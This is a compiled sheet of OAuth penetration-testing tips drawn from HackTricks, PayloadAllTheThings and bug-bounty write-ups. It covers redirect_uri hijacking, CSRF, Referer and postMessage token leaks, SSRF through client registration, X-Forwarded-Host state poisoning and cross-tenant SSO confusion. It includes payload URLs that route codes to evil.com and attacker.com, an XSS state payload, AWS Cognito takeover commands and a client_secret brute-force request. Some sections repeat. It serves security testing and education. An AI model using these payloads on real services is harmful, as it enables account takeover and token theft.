# OAuth — Tips

37 tips, payloads and methodology notes.

## Basic Information <a href="#d4a8" id="d4a8"></a>

OAuth has several versions and grant types; [oauth.net provides a concise OAuth 2.0 overview](https://oauth.net/2/) and a focused guide to the [authorization-code grant](https://oauth.net/2/grant-types/authorization-code/). This page focuses on that widely used grant, an **authorization framework that lets an application access or perform approved actions on a user's resources managed by another service**. Consider a hypothetical website _**https://example.com**_, designed to **showcase all your social media posts**, including private ones. To achieve this, OAuth 2.0 is employed. _https://example.com_ will request your permission to **access your social media posts**. Consequently, a consent screen will appear on _https://socialmedia.com_, outlining the **permissions being requested and the developer making the request**. Upon your authorization, _https://example.com_ gains the ability to **access your posts on your behalf**. It's essential to grasp the following components within the OAuth 2.0 framework: - **resource owner**: You, as the **user/entity**, authorize access to your resource, like your social media account posts. - **resource server**: The **server managing …

> Source: HackTricks

---

## Client Confusion Attack

In a **Client Confusion Attack**, an application using the OAuth Implicit Flow fails to verify that the final access token is specifically generated for its own Client ID. An attacker sets up a public website that uses Google’s OAuth Implicit Flow, tricking thousands of users into logging in and thereby harvesting access tokens intended for the attacker’s site. If these users also have accounts on another vulnerable website that does not validate the token's Client ID, the attacker can reuse the harvested tokens to impersonate the victims and take over their accounts.

> Source: HackTricks

---

## Redirect Scheme Hijacking

In mobile OAuth implementations, apps use **custom URI schemes** to receive redirects with Authorization Codes. However, because multiple apps can register the same scheme on a device, the assumption that only the legitimate client controls the redirect URI is violated. On Android, for instance, an Intent URI like `com.example.app://` oauth is caught based on the scheme and optional filters defined in an app’s intent-filter. Since Android’s intent resolution can be broad—especially if only the scheme is specified—an attacker can register a malicious app with a carefully crafted intent filter to hijack the authorization code. This can **enable an account takeover** either through user interaction (when multiple apps are eligible to handle the intent) or via bypass techniques that exploit overly specific filters, as detailed by Ostorlab's assessment flowchart.

> Source: HackTricks

---

## Scope Upgrade Attack

The **Authorization Code Grant** type involves secure server-to-server communication for transmitting user data. However, if the **Authorization Server** implicitly trusts a scope parameter in the Access Token Request (a parameter not defined in the RFC), a malicious application could upgrade the privileges of an authorization code by requesting a higher scope. After the **Access Token** is generated, the **Resource Server** must verify it: for JWT tokens, this involves checking the JWT signature and extracting data such as client_id and scope, while for random string tokens, the server must query the Authorization Server to retrieve the token’s details.

> Source: HackTricks

---

## AWS Cognito <a href="#bda5" id="bda5"></a>

In this bug bounty report: [**https://security.lauritz-holtmann.de/advisories/flickr-account-takeover/**](https://security.lauritz-holtmann.de/advisories/flickr-account-takeover/) you can see that the **token** that **AWS Cognito** gives back to the user might have **enough permissions to overwrite the user data**. Therefore, if you can **change the user email for a different user email**, you might be able to **take over** others accounts.

```bash
# Read info of the user aws cognito-idp get-user --region us-east-1 --access-token eyJraWQiOiJPVj[...] # Change email address aws cognito-idp update-user-attributes --region us-east-1 --access-token eyJraWQ[...] --user-attributes Name=email,Value=imaginary@flickr.com { "CodeDeliveryDetailsList": [ { "Destination": "i***@f***.com", "DeliveryMedium": "EMAIL", "AttributeName": "email" } ] }
```

For more detailed info about how to abuse AWS Cognito check [AWS Cognito - Unauthenticated Enum Access](https://cloud.hacktricks.wiki/en/pentesting-cloud/aws-security/aws-unauthenticated-enum-access/aws-cognito-unauthenticated-enum.html).

> Source: HackTricks

---

## Abusing other Apps tokens <a href="#bda5" id="bda5"></a>

As [**mentioned in this writeup**](https://salt.security/blog/oh-auth-abusing-oauth-to-take-over-millions-of-accounts), OAuth flows that expect to receive the **token** (and not a code) could be vulnerable if they not check that the token belongs to the app. This is because an **attacker** could create an **application supporting OAuth and login with Facebook** (for example) in his own application. Then, once a victim logins with Facebook in the **attackers application**, the attacker could get the **OAuth token of the user given to his application, and use it to login in the victim OAuth application using the victims user token**. > [!CAUTION] > Therefore, if the attacker manages to get the user access his own OAuth application, he will be able to take over the victims account in applications that are expecting a token and aren't checking if the token was granted to their app ID.

> Source: HackTricks

---

## Access Token Stored in Browser History

The core guarantee of the Authorization Code grant is that **access tokens never reach the resource owner’s browser**. When implementations leak tokens client-side, any minor bug (XSS, Referer leak, proxy logging) becomes instant account compromise. Always check for: - **Tokens in URLs** – if `access_token` appears in the query/fragment, it lands in browser history, server logs, analytics, and Referer headers sent to third parties. - **Tokens transiting untrusted middleboxes** – returning tokens over HTTP or through debugging/corporate proxies lets network observers capture them directly. - **Tokens stored in JavaScript state** – React/Vue stores, global variables, or serialized JSON blobs expose tokens to every script on the origin (including XSS payloads or malicious extensions). - **Tokens persisted in Web Storage** – `localStorage`/`sessionStorage` retain tokens long after logout on shared devices and are script-accessible. Any of these findings usually upgrades otherwise “low” bugs (like a CSP bypass or DOM XSS) into full API takeover because the attacker can simply read and replay the leaked bearer token.

> Source: HackTricks

---

## Authorization/Refresh Token not bound to client

If you can get the **authorization code** and **redeem it for a different client/app**, you can takeover other accounts. Test for weak binding by: - Capturing a `code` for **app A** and sending it to **app B’s token endpoint**; if you still receive a token, audience binding is broken. - Trying first-party token minting endpoints that should be restricted to their own client IDs; if they accept arbitrary `state`/`app_id` while only validating the code, you effectively perform an **authorization-code swap** to mint higher-privileged first-party tokens. - Checking whether client binding ignores nonce/redirect URI mismatches. If an error page still loads SDKs that log `location.href`, combine with Referer/telemetry leaks to steal codes and redeem them elsewhere. Any endpoint that exchanges `code` → token **must** verify the issuing client, redirect URI, and nonce; otherwise, a stolen code from any app can be upgraded to a first-party access token.

> Source: HackTricks

---

## Disclosure of Secrets <a href="#e177" id="e177"></a>

The `client_id` is intentionally public, but the **`client_secret` must never be recoverable by end users**. Authorization Code deployments that embed the secret in **mobile APKs, desktop clients, or single-page apps** effectively hand that credential to anyone who can download the package. Always inspect public clients by: - Unpacking the APK/IPA, desktop installer, or Electron app and grepping for `client_secret`, Base64 blobs that decode to JSON, or hard-coded OAuth endpoints. - Reviewing bundled config files (plist, JSON, XML) or decompiled strings for client credentials. Once the attacker extracts the secret they only need to steal any victim authorization `code` (via a weak `redirect_uri`, logs, etc.) to independently hit `/token` and mint access/refresh tokens without involving the legitimate app. Treat public/native clients as **incapable of holding secrets**—they should instead rely on PKCE (RFC 7636) to prove possession of a per-instance code verifier instead of a static secret. During testing, confirm whether PKCE is mandatory and whether the backend actually rejects token exchanges that omit either the `client_secret` **or** a valid `code_verifier`.

> Source: HackTricks

---

## Everlasting Authorization Code

Authorization codes must be **short-lived, single-use, and replay-aware**. When assessing a flow, capture a `code` and: - **Test the lifetime** – RFC 6749 recommends minutes, not hours. Try redeeming the code after 5–10 minutes; if it still works, the exposure window for any leaked code is excessive. - **Test sequential reuse** – send the same `code` twice. If the second request yields another token, attackers can clone sessions indefinitely. - **Test concurrent redemption/race conditions** – fire two token requests in parallel (Burp intruder, turbo intruder). Weak issuers sometimes grant both. - **Observe replay handling** – a reuse attempt should not only fail but also revoke any tokens already minted from that code. Otherwise, a detected replay leaves the attacker’s first token active. Combining a replay-friendly code with any `redirect_uri` or logging bug allows persistent account access even after the victim completes the legitimate login.

> Source: HackTricks

---

## OAuth ROPC flow - 2 FA bypass <a href="#b440" id="b440"></a>

According to [**this blog post**](https://cybxis.medium.com/a-bypass-on-gitlabs-login-email-verification-via-oauth-ropc-flow-e194242cad96), the Resource Owner Password Credentials flow accepts a **username and password** directly. If that path returns a broadly privileged token without enforcing the account's second factor, the token can bypass 2FA.

> Source: HackTricks

---

## SSRFs parameters <a href="#bda5" id="bda5"></a>

… for **Server-Side Request Forgery (SSRF)** attacks. This endpoint allows OAuth servers to receive details about client applications, including sensitive URLs that could be exploited. **Key Points:** - **Dynamic Client Registration** is often mapped to `/register` and accepts details like `client_name`, `client_secret`, `redirect_uris`, and URLs for logos or JSON Web Key Sets (JWKs) via POST requests. - This feature adheres to specifications laid out in **RFC7591** and **OpenID Connect Registration 1.0**, which include parameters potentially vulnerable to SSRF. - The registration process can inadvertently expose servers to SSRF in several ways: - **`logo_uri`**: A URL for the client application's logo that might be fetched by the server, triggering SSRF or leading to XSS if the URL is mishandled. - **`jwks_uri`**: A URL to the client's JWK document, which if maliciously crafted, can cause the server to make outbound requests to an attacker-controlled server. - **`sector_identifier_uri`**: References a JSON array of `redirect_uris`, which the server might fetch, creating an SSRF opportunity. - **`request_uris`**: Lists allowed request URIs for the client, which can be exploited if …

> Source: HackTricks

---

## Oauth

▪ There are many vulnerabilities in Oauth that can lead to account takeover ▪ 1- Open redirect ▪ 2- Csrf Via login ▪ 3- Csrf via integration ▪ 4- Xss via Oauth open redirect: whitelist in server database (passes only shitelisted websites) This vulnerability is the result of improper verification of the redirect_uri parameter. Due to the way the OAuth flow works, an attacker is able to impersonate the victim and steal their access token by manipulating the redirect_uri parameter to a system under their control. If the redirect_uri is not properly verified by the authorization server, an attacker is able to manipulate it to conduct such an attack. ▪ http://google.com/authorization/auth?response_type=code&client_id=0e8f12335b0bf225&redirect_uri=http://attacker.com/callback&state=somevalue ▪ Here the attacker changed the redirect_uri to his site as when the victim clicks the link google will send the code to the hacker. ▪ Step 2 Would be : ▪ …

---

## Oauth

/oauth/token/google HTTP/1.1 Host: target.com User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36 ... Referer: https://evil.com -- If Oauth redirect_url tampering didn't work, try tampering host header -- Pre Account Takeover: Create an account with victim@gmail.com with normal functionality. Create account with victim@gmail.com using OAuth functionality. Now try to login using previous credentials. -- OAuth Token Re-use. -- Missing or broken state parameter (CSRF Bypass) -- Lack of origin check (Lack_Of_Origin_Check.html) -- Open Redirection on another endpoint ---> Redirect to that endpoint via redirect_uri -- Look for additional parameters in the requests. For example, if there is an email parameter after signin (i.e. code=OAUTH_TOKEN&state=ANTI.CSRF.TOKEN&email=attacker@gmail.com) then try to change the email parameter to victim's email. -- Try to remove email from the scope and add victim's email manually. -- Only company's email is allowed? Replace hd=company.com to hd=gmail.com -- Check for client_secret parameter in burp search/github dorking. -- Go to the browser history and check if the token is …

---

## OAuth Misconfiguration

> OAuth is a widely-used authorization framework that allows third-party applications to access user data without exposing user credentials. However, improper configuration and implementation of OAuth can lead to severe security vulnerabilities. This document explores common OAuth misconfigurations, potential attack vectors, and best practices for mitigating these risks.

> Source: PayloadAllTheThings

---

## Cross-Site Request Forgery

Applications that do not check for a valid CSRF token in the OAuth callback are vulnerable. This can be exploited by initializing the OAuth flow and intercepting the callback (`https://example.com/callback?code=AUTHORIZATION_CODE`). This URL can be used in CSRF attacks. > The client MUST implement CSRF protection for its redirection URI. This is typically accomplished by requiring any request sent to the redirection URI endpoint to include a value that binds the request to the user-agent's authenticated state. The client SHOULD utilize the "state" request parameter to deliver this value to the authorization server when making an authorization request.

> Source: PayloadAllTheThings

---

## Grabbing OAuth Token via redirect_uri

Redirect to a controlled domain to get the access token

```powershell
https://www.example.com/signin/authorize?[...]&redirect_uri=https://demo.example.com/loginsuccessful https://www.example.com/signin/authorize?[...]&redirect_uri=https://localhost.evil.com
```

Redirect to an accepted Open URL in to get the access token

```powershell
https://www.example.com/oauth20_authorize.srf?[...]&redirect_uri=https://accounts.google.com/BackToAuthSubTarget?next=https://evil.com https://www.example.com/oauth2/authorize?[...]&redirect_uri=https%3A%2F%2Fapps.facebook.com%2Fattacker%2F
```

OAuth implementations should never whitelist entire domains, only a few URLs so that “redirect_uri” can’t be pointed to an Open Redirect. Sometimes you need to change the scope to an invalid one to bypass a filter on redirect_uri:

```powershell
https://www.example.com/admin/oauth/authorize?[...]&scope=a&redirect_uri=https://evil.com
```

> Source: PayloadAllTheThings

---

## OAuth Private Key Disclosure

Some Android/iOS app can be decompiled and the OAuth Private key can be accessed.

> Source: PayloadAllTheThings

---

## Stealing OAuth Token via referer

> Do you have HTML injection but can't get XSS? Are there any OAuth implementations on the site? If so, setup an img tag to your server and see if there's a way to get the victim there (redirect, etc.) after login to steal OAuth tokens via referer - [@abugzlife1](https://twitter.com/abugzlife1/status/1125663944272748544)

> Source: PayloadAllTheThings

---

## Executing XSS via redirect_uri

```powershell
https://example.com/oauth/v1/authorize?[...]&redirect_uri=data%3Atext%2Fhtml%2Ca&state=<script>alert('XSS')</script>
```

---

## Authorization Code Rule Violation

> The client MUST NOT use the authorization code  more than once.  

If an authorization code is used more than once, the authorization server MUST deny the request
and SHOULD revoke (when possible) all tokens previously issued based on that authorization code.

---

## Basic Information <a href="#d4a8" id="d4a8"></a>

OAuth has several versions and grant types; [oauth.net provides a concise OAuth 2.0 overview](https://oauth.net/2/) and a focused guide to the [authorization-code grant](https://oauth.net/2/grant-types/authorization-code/). This page focuses on that widely used grant, an **authorization framework that lets an application access or perform approved actions on a user's resources managed by another service**.

Consider a hypothetical website _**https://example.com**_, designed to **showcase all your social media posts**, including private ones. To achieve this, OAuth 2.0 is employed. _https://example.com_ will request your permission to **access your social media posts**. Consequently, a consent screen will appear on _https://socialmedia.com_, outlining the **permissions being requested and the developer making the request**. Upon your authorization, _https://example.com_ gains the ability to **access your posts on your behalf**.

It's essential to grasp the following components within the OAuth 2.0 framework:

- **resource owner**: You, as the **user/entity**, authorize access to your resource, like your social media account posts.
- **resource server**: The **server managing authenticated requests** after the application has secured an `access token` on behalf of the `resource owner`, e.g., **https://socialmedia.com**.
- **client application**: The **application seeking authorization** from the `resource owner`, such as **https://example.com**.
- **authorization server**: The **server that issues `access tokens`** to the `client application` following the successful authentication of the `resource owner` and securing authorization, e.g., **https://socialmedia.com**.
- **client_id**: A public, unique identifier for the application.
- **client_secret:** A confidential key, known solely to the application and the authorization server, used for generating `access_tokens`.
- **response_type**: A value specifying **the type of token requested**, like `code`.
- **scope**: The **level of access** the `client application` is requesting from the `resource owner`.
- **redirect_uri**: The **URL to which the user is redirected after authorization**. This typically must align with the pre-registered redirect URL.
- **state**: A parameter to **maintain data across the user's redirection to and from the authorization server**. Its uniqueness is critical for serving as a **CSRF protection mechanism**.
- **grant_type**: A parameter indicating **the grant type and the type of token to be returned**.
- **code**: The authorization code from the `authorization server`, used in tandem with `client_id` and `client_secret` by the client application to acquire an `access_token`.
- **access_token**: The **token that the client application uses for API requests** on behalf of the `resource owner`.
- **refresh_token**: Enables the application to **obtain a new `access_token` without re-prompting the user**.

---

## Basic Information <a href="#d4a8" id="d4a8"></a> — Flow

The **actual OAuth flow** proceeds as follows:

1. You navigate to [https://example.com](https://example.com) and select the “Integrate with Social Media” button.
2. The site then sends a request to [https://socialmedia.com](https://socialmedia.com) asking for your authorization to let https://example.com’s application access your posts. The request is structured as:

```
https://socialmedia.com/auth
?response_type=code
&client_id=example_clientId
&redirect_uri=https%3A%2F%2Fexample.com%2Fcallback
&scope=readPosts
&state=randomString123
```

3. You are then presented with a consent page.
4. Following your approval, Social Media sends a response to the `redirect_uri` with the `code` and `state` parameters:

```
https://example.com?code=uniqueCode123&state=randomString123
```

5. https://example.com utilizes this `code`, together with its `client_id` and `client_secret`, to make a server-side request to obtain an `access_token` on your behalf, enabling access to the permissions you consented to:

```
POST /oauth/access_token
Host: socialmedia.com
...{"client_id": "example_clientId", "client_secret": "example_clientSecret", "code": "uniqueCode123", "grant_type": "authorization_code"}
```

6. Finally, `https://example.com` uses the `access_token` to call the Social Media resource server and access the posts covered by the approved scope.

---

## XSS in redirect implementation <a href="#bda5" id="bda5"></a>

As mentioned in this bug bounty report [https://blog.dixitaditya.com/2021/11/19/account-takeover-chain.html](https://blog.dixitaditya.com/2021/11/19/account-takeover-chain.html) it might be possible that the redirect **URL is being reflected in the response** of the server after the user authenticates, being **vulnerable to XSS**. Possible payload to test:

```
https://app.victim.com/login?redirectUrl=https://app.victim.com/dashboard</script><h1>test</h1>
```

---

## Client Secret Bruteforce

You can try to **bruteforce the client_secret** of a service provider with the identity provider in order to be try to steal accounts.\
The request to BF may look similar to:

```
POST /token HTTP/1.1
content-type: application/x-www-form-urlencoded
host: 10.10.10.10:3000
content-length: 135
Connection: close

code=77515&redirect_uri=http%3A%2F%2F10.10.10.10%3A3000%2Fcallback&grant_type=authorization_code&client_id=public_client_id&client_secret=[bruteforce]
```

---

## Referer/Header/Location artifacts leaking Code + State

Once the client has the **code and state**, if they surface in **`location.href`** or **`document.referrer`** and are forwarded to third parties, they leak. Two recurring patterns:

- **Classic Referer leak**: after the OAuth redirect, any navigation that keeps `?code=&state=` in the URL will push them into the **Referer** header sent to CDNs/analytics/ads.
- **Telemetry/analytics confused deputy**: some SDKs (pixels/JS loggers) react to `postMessage` events and then **send the current `location.href`/`referrer` to backend APIs using a token supplied in the message**. If you can inject your own token into that flow (e.g., via an attacker-controlled postMessage relay), you can later read the SDK’s API request history/logs and recover the victim’s OAuth artifacts embedded in those requests.

---

## Happy Paths, XSS, Iframes & Post Messages to leak code & state values

[**Check this post**](https://labs.detectify.com/writeups/account-hijacking-using-dirty-dancing-in-sign-in-oauth-flows/#gadget-2-xss-on-sandbox-third-party-domain-that-gets-the-url)

---

## AWS Cognito <a href="#bda5" id="bda5"></a>

In this bug bounty report: [**https://security.lauritz-holtmann.de/advisories/flickr-account-takeover/**](https://security.lauritz-holtmann.de/advisories/flickr-account-takeover/) you can see that the **token** that **AWS Cognito** gives back to the user might have **enough permissions to overwrite the user data**. Therefore, if you can **change the user email for a different user email**, you might be able to **take over** others accounts.

```bash
```

---

## Two links & cookie <a href="#bda5" id="bda5"></a>

According to [**this writeup**](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f), an attacker could make a victim open a page whose **`returnUrl`** pointed to the attacker's host. The value was stored in an `RU` cookie, and a later prompt asked whether the user wanted to grant that host access.

The attacker could initiate the **OAuth flow** in one tab to set the `RU` cookie, close it before the warning appeared, and open a new tab without the visible `returnUrl`. The new prompt omitted the attacker's host even though the cookie still caused the token to be redirected there.

---

## Prompt Interaction Bypass <a href="#bda5" id="bda5"></a>

As explained in [**this video**](https://www.youtube.com/watch?v=n9x7_J_a_7Q), some OAuth implementations accept **`prompt=none`** to avoid interactive confirmation when the user is already logged in.

---

## response_mode

As [**explained in this video**](https://www.youtube.com/watch?v=n9x7_J_a_7Q), **`response_mode`** can select how the authorization response is returned:

- `response_mode=query` -> The code is provided inside a GET parameter: `?code=2397rf3gu93f`
- `response_mode=fragment` -> The code is provided inside the URL fragment parameter `#code=2397rf3gu93f`
- `response_mode=form_post` -> The code is provided inside a POST form with an input called `code` and the value
- `response_mode=web_message` -> The code is sent in a postMessage payload: `window.opener.postMessage({"code": "asdasdasd...`

---

## SSRFs parameters <a href="#bda5" id="bda5"></a>

[**Check this research**](https://portswigger.net/research/hidden-oauth-attack-vectors) **For further details of this technique.**

Dynamic Client Registration in OAuth serves as a less obvious but critical vector for security vulnerabilities, specifically for **Server-Side Request Forgery (SSRF)** attacks. This endpoint allows OAuth servers to receive details about client applications, including sensitive URLs that could be exploited.

**Key Points:**

- **Dynamic Client Registration** is often mapped to `/register` and accepts details like `client_name`, `client_secret`, `redirect_uris`, and URLs for logos or JSON Web Key Sets (JWKs) via POST requests.
- This feature adheres to specifications laid out in **RFC7591** and **OpenID Connect Registration 1.0**, which include parameters potentially vulnerable to SSRF.
- The registration process can inadvertently expose servers to SSRF in several ways:
  - **`logo_uri`**: A URL for the client application's logo that might be fetched by the server, triggering SSRF or leading to XSS if the URL is mishandled.
  - **`jwks_uri`**: A URL to the client's JWK document, which if maliciously crafted, can cause the server to make outbound requests to an attacker-controlled server.
  - **`sector_identifier_uri`**: References a JSON array of `redirect_uris`, which the server might fetch, creating an SSRF opportunity.
  - **`request_uris`**: Lists allowed request URIs for the client, which can be exploited if the server fetches these URIs at the start of the authorization process.

**Exploitation Strategy:**

- SSRF can be triggered by registering a new client with malicious URLs in parameters like `logo_uri`, `jwks_uri`, or `sector_identifier_uri`.
- While direct exploitation via `request_uris` may be mitigated by whitelist controls, supplying a pre-registered, attacker-controlled `request_uri` can facilitate SSRF during the authorization phase.

---

## OAuth providers Race Conditions

If the platform you are testing is an OAuth provider [**read this to test for possible Race Conditions**](race-condition.md).

---

## Idle-401 in Repeater while the browser stays logged in = a background refresh exchange - capture it and test cross-session refresh-token replay

When a request parked in Burp Repeater starts returning 401 after ~10 minutes idle while the same action in the browser works without any re-login prompt, an automatic token-refresh flow is running: passively monitor the browser's network tab WITHOUT interacting with the page and capture the background POST to the auth domain (e.g. auth.target.com/oauth/token with grant_type=refresh_token, refresh_token, client_id - note client_id is stable per interface/entry-domain). Then test the binding: create a second account, take ITS refresh_token, and send the refresh POST from the first account's session - if the server returns the SECOND user's JWT access token, the refresh grant is not bound to the authenticated session (full impersonation given any leaked refresh token). P5 lesson from this instance: the finding graded below floor because the refresh token itself was an unguessable UUID with no acquisition vector - the missing-binding bug only pays when chained with a token-leak (XSS, logs, referrer, archive); hunt the leak lane before reporting the binding gap alone. Static refresh tokens (unchanged for months) amplify any leak.

> Source: https://medium.com/@mhmodgm54/insecure-refresh-token-usage-leads-to-account-takeover-idor-14c4a9ec504b

---

## Cross-flow state_token reuse - error responses still issue tokens, and the OAuth callback accepts the reset flow's token

Standard auth stack: email/password login, reCAPTCHA-protected password reset, Google OAuth. (1) Corrupt the recaptcha_token in a password-reset request - validation fails with an error, BUT the error response still returns a live state_token; (2) the Google OAuth callback accepts parameters including state_token, registration parameters and an email hint; (3) initiate OAuth with your OWN account, intercept the callback, swap in the reset-flow state_token, adjust the parameters toward the registration flow, and modify the email hint to the victim's email; (4) the first attempt errors and offers a 'Start over' link - clicking it lands on a registration page with the VICTIM's email already pre-filled (the system trusts the state_token for user context); (5) set a password and submit - no email confirmation, no OTP, no identity check - and you are logged in as the victim. Zero-click account takeover. Root causes: tokens issued even on failed validation; the token is accepted across flows without being bound to the originating flow or user; client-supplied parameters determine the account identity. Battery: (1) inspect ERROR responses for issued tokens - a failed validation that still returns a state/session/flow token has minted a reusable credential; (2) collect tokens from every flow (reset, OAuth, registration, verification) and cross-test them in each other's callbacks and continuation endpoints - state tokens are frequently flow-agnostic; (3) when a swapped-token request errors but offers a restart/start-over path, TAKE IT - the restart often retains the tampered context; (4) pre-filled fields on the post-restart page reveal whose identity context the token selected - that is the victim-confirmation step.

> Source: https://medium.com/@ohmyleg_/how-a-small-validation-flaw-led-to-a-0-click-account-takeover-4fa944dce03e

---

## The header that signed itself - X-Forwarded-Host poisons a server-signed OAuth state that routes the authorization code, completing an unauthenticated ATO when the exchange lacks PKCE and session binding

P1 critical, full unauthenticated account takeover on a multi-tenant SaaS with Google SSO (login.target.com is the shared SSO front door; after Google authenticates you, the app bounces you back to your org's subdomain - the state parameter carries 'which org do I send this person back to'). The state format: <nonce>.<https://org.target.com>:<timestamp>:<hmac> - an actual origin in plaintext inside a signed value. THE ONE-SENTENCE ROOT CAUSE: 'The server didn't trust the attacker. It just signed whatever the attacker said and then trusted its own signature.' THE THREE WALLS (and what each actually proves): (1) Host override to attacker.com -> Cloudflare 403 - the edge rejects hostnames it does not know; this proves the request NEVER GOT ROUTED to the app, NOT that the app validates the Host (read edge blocks carefully - 'never reached the app' and 'the app validates' are completely different facts); (2) Google's redirect_uri is exact-match pinned to the registered URI list - you cannot move, append, or smuggle where Google sends the code (effectively sanitized from the attacker side); (3) the HMAC on the state - the signed value cannot be rewritten. THE SEAM: apps behind proxies rarely read Host directly - they read what the load balancer forwarded: X-Forwarded-Host. Keep Host completely legitimate (so Cloudflare routes happily) and put the attacker domain in the forwarded header: GET /googlelogin with Host: org.target.com and X-Forwarded-Host: attacker.com? -> the response state becomes <NONCE>.<https://attacker.com?>:<TIMESTAMP>:<VALID_HMAC> with a matching Set-Cookie oauth2XsrfState - the attacker's domain, inside a value signed by the target, for free, as an unauthenticated user with no account in that org. The server had just become my signing service. NOTE THE ? - the trailing punctuation appended to the injected host is not decoration: it controls what happens to everything glued on after when the host gets concatenated into a URL (query-position control over the final redirect). THE SECOND REDIRECT: the redirect_uri is still the target's, so Google hands the victim's code to login.target.com/oauthcallback - and the app then redirects the AUTHORIZATION CODE to the host embedded inside the signed state: Location: https://attacker.com/oauthcblogin?code=<CODE>&state=<SIGNED_STATE>. Google guarded its own doorstep perfectly - and then the app picked up the package and forwarded it to the address written on the note it had signed itself. The signature was working perfectly; that was the problem - it was faithfully enforcing a decision that never should have been trusted. THE EXCHANGE: /oauthcblogin?code=<VICTIM_CODE>&state=<SIGNED_STATE> with the attacker's own oauth2XsrfState cookie - the CSRF cookie check passes TRIVIALLY because the attacker created both halves (attacker state, attacker cookie, victim's code). No PKCE. No re-validation of the org origin at exchange time. No binding between the authorization code and whoever initiated the flow - three separate places this could have stopped, and it went through all of them. Response: a JWT containing the victim's email and ID -> POST /api/auth/saveAuth -> full session cookies -> GET /api/user returns the victim's profile. Unauthenticated attacker -> complete ATO; no password, no phishing page, no compromise of Google - the victim types their credentials into the real accounts.google.com and sees nothing unusual. Because login.target.com is the shared SSO front door, EVERY cloud tenant using Google SSO sits behind the same flow (an admin phished this way loses apps, workflows, databases, secrets, and every org integration). ROOT-CAUSE TRIO: (1) /googlelogin derives orgOrigin from the client-controlled X-Forwarded-Host header and signs it with the server HMAC; (2) /oauthcallback trusts the signed state and redirects the Google authorization code to the host embedded inside it; (3) /oauthcblogin exchanges the code without enforcing PKCE, validating the original org origin, or binding the code to the original OAuth session. Battery: (1) in any OAuth flow, READ the state parameter format - a non-opaque state (URLs, hostnames, emails inside it) is a routing instruction waiting to be poisoned; ask what the app does with each embedded field after callback; (2) when Host overrides die at the edge (Cloudflare/WAF 403), do NOT conclude the app validates the host - retry with a legitimate Host plus X-Forwarded-Host carrying the attacker value (also try Forwarded, X-Forwarded-Server, X-HTTP-Host-Override, X-Original-Host): a valid host for the edge, a hostile host for the app; (3) if the app SIGNS client-influenced input (state, tokens, links), feed your attacker-controlled value through the legitimate signing path - the signature then protects YOUR value (attack the generation path, not the crypto); (4) append trailing punctuation (?, #, /) to injected hosts to control concatenation when the host is glued into redirect URLs; (5) at the code-exchange endpoint, check whether the XSRF/state cookie pairing can be satisfied ENTIRELY by the attacker (attacker-minted state + attacker cookie + victim code = trivial pass) and whether PKCE/code-session binding is enforced; (6) remember the full chain needs all three legs - a poisoned signed state only becomes ATO when the code redirect AND the lax exchange line up; report the chain, not the header.

> Source: https://uchihamrx.medium.com/the-header-that-signed-itself-full-account-takeover-in-a-google-sso-flow-940ed68b77e2

---

## Cross-tenant SSO configuration transplant - swap the auth-discovery response's SSO routing fields for another tenant's values, redirect the victim tenant's login to YOUR identity provider, mint an assertion for a duplicate of the victim admin's email, and the app's global email lookup issues an admin session for the wrong organization (everything protocol-valid)

Real assessment finding on a multi-tenant SaaS (anonymized): Cross-Tenant SSO Authentication Confusion Leading to Organization Account Takeover. THE SETUP: standard multi-tenant model - organizations with separate users/roles/data; TRIAL signup gives a separate tenant WITH administrative access, and tenant admins can configure an EXTERNAL IDENTITY PROVIDER for their org. The attacker created Organization A (trial), configured an IdP under their control, and targeted an administrator of Organization B - knowing only their EMAIL ADDRESS. THE SECURE MODEL (what multi-tenant SSO must establish): which tenant initiated the authentication + which SSO configuration belongs to that tenant + whether the IdP is authorized for THAT tenant + whether the response belongs to the original login transaction + whether the returned identity maps to a user INSIDE that same tenant. The vulnerable app's effective decision: valid SSO response + matching email address = authenticated session. THE ATTACK: (1) initiate a normal login flow for a user in Organization A - the app's AUTHENTICATION-DISCOVERY response returns SSO-related fields (auth type, SAML routing info, IdP direction); save Organization A's values; (2) initiate the login flow for the Organization B administrator and INTERCEPT the discovery response - replace the absent/different SSO fields with Organization A's values; the browser is redirected to the ATTACKER'S IdP (the first failure: SSO configuration associated with one tenant influenced another tenant's authentication flow); (3) inside the attacker's IdP, create a user with the SAME EMAIL ADDRESS as Organization B's administrator - 'email addresses are identifiers, they are not proof that an identity provider is trusted by every organization in which that address may appear'; (4) authenticate through the attacker's IdP with the duplicate identity - the IdP issues a genuinely valid assertion (real signature, real authentication of the identity that exists inside the attacker's domain); (5) the app accepts the valid response, resolves the email address GLOBALLY (not within the tenant attached to the transaction), locates Organization B's administrator, and issues an authenticated admin session for Organization B. THE ESSENCE: 'The application proved that my IdP authenticated the identity. It failed to prove that my IdP was AUTHORIZED to authenticate identities for Organization B.' No forged signature, no stolen assertion, no compromised IdP, no victim interaction - every authentication component worked exactly as designed; the failure was connecting valid components to the wrong security context ('authentication' answered, 'authorization of the IdP for this tenant' never asked). ROOT CAUSE (black-box inferred): the IdP-to-tenant binding was missing (Organization A's IdP could be inserted into Organization B's flow at all) AND the returned identity was resolved by global email search rather than within the transaction's tenant - either alone changes the outcome. Impact: tenant-admin compromise = org users/roles, business data, integrations, API credentials, billing, user management, persistence options - organization-level failure of the primary isolation boundary. FIX SHAPE: make the tenant context IMMUTABLE throughout authentication - server-side determination of the intended tenant and its SSO configuration before any redirect (the browser must never decide which SSO configuration applies by modifying returned fields); bind the login transaction to tenant + approved SSO config + expected IdP + initiating session + single-use state; on response, verify the responding IdP is the one selected at flow start; resolve the returned identity ONLY within the already-fixed tenant ('never let the authentication response decide which tenant receives the session'). Battery: (1) on any multi-tenant app with per-tenant SSO/SAML/OIDC configuration: register a trial tenant, configure your OWN IdP, and capture your tenant's auth-discovery SSO routing fields; (2) start the login flow for a user (ideally an ADMIN) of ANOTHER tenant, intercept the discovery response, and TRANSPLANT your tenant's SSO values - does the flow redirect to your IdP?; (3) if yes: create a duplicate of the victim's email in your IdP and complete a fully valid assertion - does the app map you into the victim's account?; (4) test whether user resolution is GLOBAL or tenant-scoped (the email-duplicate probe distinguishes them); (5) check whether tenant identifiers survive the complete redirect flow and whether the callback is bound to the initiating tenant; (6) test state/transaction values for cross-organization replay; (7) test privileged and non-privileged victim accounts separately; (8) remember the trial-signup primitive: the ability to create a tenant AND configure its SSO is the entire attacker-side requirement - low initial access, org-level impact.

